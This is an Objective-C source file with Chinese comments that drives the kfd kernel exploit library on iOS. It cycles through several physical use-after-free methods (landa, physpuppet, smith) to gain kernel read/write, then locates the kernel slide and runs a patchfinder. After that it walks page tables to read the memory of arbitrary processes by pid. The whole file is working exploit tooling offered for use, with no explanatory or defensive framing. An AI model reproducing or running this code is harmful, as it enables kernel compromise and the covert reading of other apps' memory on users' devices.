// obs_kernel.m —— 内核读写封装（调用 kfund 的 krw 层，不直接包含 libkfd.h）
//
// 注意：libkfd 是「纯头文件实现」，只能被一个编译单元包含，否则会重复定义。
// krw.m 已经包含了它，本文件只使用 krw.h 暴露的接口。

#import <Foundation/Foundation.h>
#include <setjmp.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <sys/resource.h>

#include "fun/krw.h"
#include "kpf/patchfinder.h"

// libkfd 失败路径里的 exit(1) 被 -Dexit=obs_kfd_exit_hook 重定向到下面这个函数
static jmp_buf g_jb;
static volatile int g_jb_active = 0;

void obs_kfd_exit_hook(int code)
{
    (void)code;
    if (g_jb_active) {
        longjmp(g_jb, 1);
    }
    // 没有可回退的上下文时静默返回，避免直接杀掉 App
}

static uint64_t g_kfd = 0;
static char g_status[256] = "未初始化";

// enum puaf_method / kread_method / kwrite_method 的数值（来自 libkfd.h）
enum {
    OBS_PUAF_PHYSPUPPET = 0,
    OBS_PUAF_SMITH      = 1,
    OBS_PUAF_LANDA      = 2
};
enum {
    OBS_KREAD_KQUEUE = 0,
    OBS_KREAD_SEM    = 1
};
enum {
    OBS_KWRITE_DUP   = 0,
    OBS_KWRITE_SEM   = 1
};

const char *obs_kernel_init(void)
{
    if (g_kfd) {
        snprintf(g_status, sizeof(g_status), "已就绪 kfd=0x%llx", (unsigned long long)g_kfd);
        return g_status;
    }

    // kfd 要求较高的 fd 上限，否则 PUAF 阶段会失败/卡住
    struct rlimit rl;
    if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
        rl.rlim_cur = rl.rlim_max;
        setrlimit(RLIMIT_NOFILE, &rl);
    }

    // 按成功率排序，逐个尝试（kfund 默认是 landa + sem_open + sem_open）
    struct { int puaf; int kread; int kwrite; unsigned pages; const char *name; } tries[] = {
        { OBS_PUAF_LANDA,      OBS_KREAD_SEM, OBS_KWRITE_SEM, 2048, "landa+sem" },
        { OBS_PUAF_PHYSPUPPET, OBS_KREAD_SEM, OBS_KWRITE_SEM, 2048, "physpuppet+sem" },
        { OBS_PUAF_PHYSPUPPET, OBS_KREAD_KQUEUE, OBS_KWRITE_DUP, 1024, "physpuppet+kqueue" },
        { OBS_PUAF_SMITH,      OBS_KREAD_SEM, OBS_KWRITE_SEM, 1024, "smith+sem" },
    };
    int tryCount = (int)(sizeof(tries) / sizeof(tries[0]));
    const char *used = "none";

    for (int i = 0; i < tryCount && !g_kfd; i++) {
        if (setjmp(g_jb) == 0) {
            g_jb_active = 1;
            g_kfd = do_kopen(tries[i].pages, tries[i].puaf, tries[i].kread, tries[i].kwrite);
            g_jb_active = 0;
        } else {
            g_jb_active = 0;
            g_kfd = 0;
        }
        if (g_kfd) used = tries[i].name;
    }

    if (!g_kfd) {
        snprintf(g_status, sizeof(g_status), "kopen 返回 0");
        return g_status;
    }

    // 必须用「链接地址 + slide」，否则 patchfinder 内部 kslide 会算成 0，符号全部找不到
    uint64_t linkAddr = get_vm_kernel_link_addr();
    uint64_t slide = get_kslide();
    uint64_t kbase = linkAddr + slide;

    if (setjmp(g_jb) == 0) {
        g_jb_active = 1;
        run_kfd_patchfinder(g_kfd, kbase);
        g_jb_active = 0;
    } else {
        g_jb_active = 0;
        snprintf(g_status, sizeof(g_status), "kopen OK(0x%llx) 但 patchfinder 失败 link=0x%llx slide=0x%llx",
                 (unsigned long long)g_kfd,
                 (unsigned long long)linkAddr,
                 (unsigned long long)slide);
        return g_status;
    }

    snprintf(g_status, sizeof(g_status), "内核读写就绪 [%s] · kfd=0x%llx · kbase=0x%llx · slide=0x%llx",
             used,
             (unsigned long long)g_kfd,
             (unsigned long long)kbase,
             (unsigned long long)get_kslide());
    return g_status;
}

int obs_kernel_read(uint64_t kaddr, void *dst, uint64_t size)
{
    if (!g_kfd || !dst || size == 0) return -1;
    if (setjmp(g_jb) == 0) {
        g_jb_active = 1;
        do_kread(kaddr, dst, size);
        g_jb_active = 0;
        return 0;
    }
    g_jb_active = 0;
    return -2;
}

int obs_kernel_write(uint64_t kaddr, const void *src, uint64_t size)
{
    if (!g_kfd || !src || size == 0) return -1;
    if (setjmp(g_jb) == 0) {
        g_jb_active = 1;
        do_kwrite((void *)src, kaddr, size);
        g_jb_active = 0;
        return 0;
    }
    g_jb_active = 0;
    return -2;
}

int obs_kernel_ready(void) { return g_kfd ? 1 : 0; }
uint64_t obs_kernel_base(void) { return get_vm_kernel_link_addr(); }
uint64_t obs_kernel_slide(void) { return g_kfd ? get_kslide() : 0; }

// MARK: - 目标进程内存读取（页表遍历）

#include "fun/proc.h"
#include "fun/offsets.h"

#define OBS_PAGE_MASK   0x0000FFFFFFFFC000ULL
#define OBS_PAGE_SIZE   0x4000ULL          // 16K
#define OBS_PAGE_OFF    0x3FFFULL

/// patchfinder 是否已把物理地址转换所需的偏移填好
int obs_offsets_ready(void)
{
    return (off_gPhysBase && off_gVirtBase && off_ptov_table) ? 1 : 0;
}

uint64_t obs_proc_task(pid_t pid)
{
    if (!g_kfd) return 0;
    uint64_t proc = getProc(pid);
    if (!proc || proc == (uint64_t)-1) return 0;
    uint64_t proc_ro = kread64(proc + off_p_proc_ro);
    if (!proc_ro) return 0;
    return kread64(proc_ro + off_p_ro_pr_task);
}

uint64_t obs_proc_pmap(pid_t pid)
{
    uint64_t task = obs_proc_task(pid);
    if (!task) return 0;
    uint64_t vmMap = kread64(task + 0x28);   // task->map
    if (!vmMap) return 0;
    return kread64(vmMap + 0x40);            // vm_map->pmap
}

/// 虚拟地址 -> 物理页基址（16K 页，4 级页表）
static uint64_t obs_translate(uint64_t tte, uint64_t va)
{
    uint64_t i1 = (va >> 36) & 0xFFF;
    uint64_t p1 = kread64(tte + i1 * 8);
    if ((p1 & 0x3) != 0x3) return 0;

    uint64_t t2 = p1 & OBS_PAGE_MASK;
    if (!t2) return 0;
    uint64_t t2k = do_phystokv(t2);
    if (!t2k) return 0;
    uint64_t i2 = (va >> 25) & 0x7FF;
    uint64_t p2 = kread64(t2k + i2 * 8);
    if ((p2 & 0x3) != 0x3) return 0;

    uint64_t t3 = p2 & OBS_PAGE_MASK;
    if (!t3) return 0;
    uint64_t t3k = do_phystokv(t3);
    if (!t3k) return 0;
    uint64_t i3 = (va >> 14) & 0x7FF;
    uint64_t p3 = kread64(t3k + i3 * 8);
    if ((p3 & 0x3) != 0x3) return 0;

    return p3 & OBS_PAGE_MASK;
}

int obs_proc_read(pid_t pid, uint64_t va, void *dst, uint64_t size)
{
    if (!g_kfd || !dst || size == 0) return -1;
    // 关键安全阀：没有物理地址转换所需的偏移就绝不遍历页表（会 panic）
    if (!obs_offsets_ready()) return -6;

    static pid_t cachedPid = 0;
    static uint64_t cachedTte = 0;
    if (cachedPid != pid || !cachedTte) {
        uint64_t pmap = obs_proc_pmap(pid);
        if (!pmap) return -3;
        cachedTte = kread64(pmap);      // pmap->tte
        if (!cachedTte) return -4;
        cachedPid = pid;
    }

    uint8_t *out = (uint8_t *)dst;
    uint64_t done = 0;
    while (done < size) {
        uint64_t cur = va + done;
        uint64_t pageBase = obs_translate(cachedTte, cur & ~OBS_PAGE_OFF);
        if (!pageBase) return -5;
        uint64_t inPage = cur & OBS_PAGE_OFF;
        uint64_t n = OBS_PAGE_SIZE - inPage;
        if (n > size - done) n = size - done;
        uint64_t srcKv = do_phystokv(pageBase + inPage);
        if (!srcKv) return -7;
        do_kread(srcKv, out + done, n);
        done += n;
    }
    return 0;
}

uint64_t obs_proc_base_probe(pid_t pid)
{
    // 用 0x100000000 试一下能否翻译（返回物理页基址，0 表示不可读）
    static pid_t cachedPid = 0;
    static uint64_t tte = 0;
    if (cachedPid != pid || !tte) {
        uint64_t pmap = obs_proc_pmap(pid);
        if (!pmap) return 0;
        tte = kread64(pmap);
        cachedPid = pid;
    }
    if (!tte) return 0;
    return obs_translate(tte, 0x100000000ULL);
}
// MARK: - proc → task → map → pmap 链路诊断
const char *obs_proc_chain(pid_t pid)
{
    static char buf[512];
    if (!g_kfd) { snprintf(buf, sizeof(buf), "内核未初始化"); return buf; }

    uint64_t kernproc = get_kernproc();
    uint64_t self = getProc(pid);
    if (!self || self == (uint64_t)-1) {
        snprintf(buf, sizeof(buf), "getProc(%d) 失败 kernproc=0x%llx off_pid=0x%x off_prev=0x%x",
                 pid, (unsigned long long)kernproc, off_p_pid, off_p_list_le_prev);
        return buf;
    }
    uint64_t proc_ro = kread64(self + off_p_proc_ro);
    uint64_t task = proc_ro ? kread64(proc_ro + off_p_ro_pr_task) : 0;
    uint64_t vmmap = task ? kread64(task + 0x28) : 0;
    uint64_t pmap = vmmap ? kread64(vmmap + 0x40) : 0;
    uint64_t tte = pmap ? kread64(pmap) : 0;

    snprintf(buf, sizeof(buf),
             "proc=0x%llx ro=0x%llx task=0x%llx map=0x%llx pmap=0x%llx tte=0x%llx | off_ro=0x%x off_task=0x%x",
             (unsigned long long)self, (unsigned long long)proc_ro,
             (unsigned long long)task, (unsigned long long)vmmap,
             (unsigned long long)pmap, (unsigned long long)tte,
             off_p_proc_ro, off_p_ro_pr_task);
    return buf;
}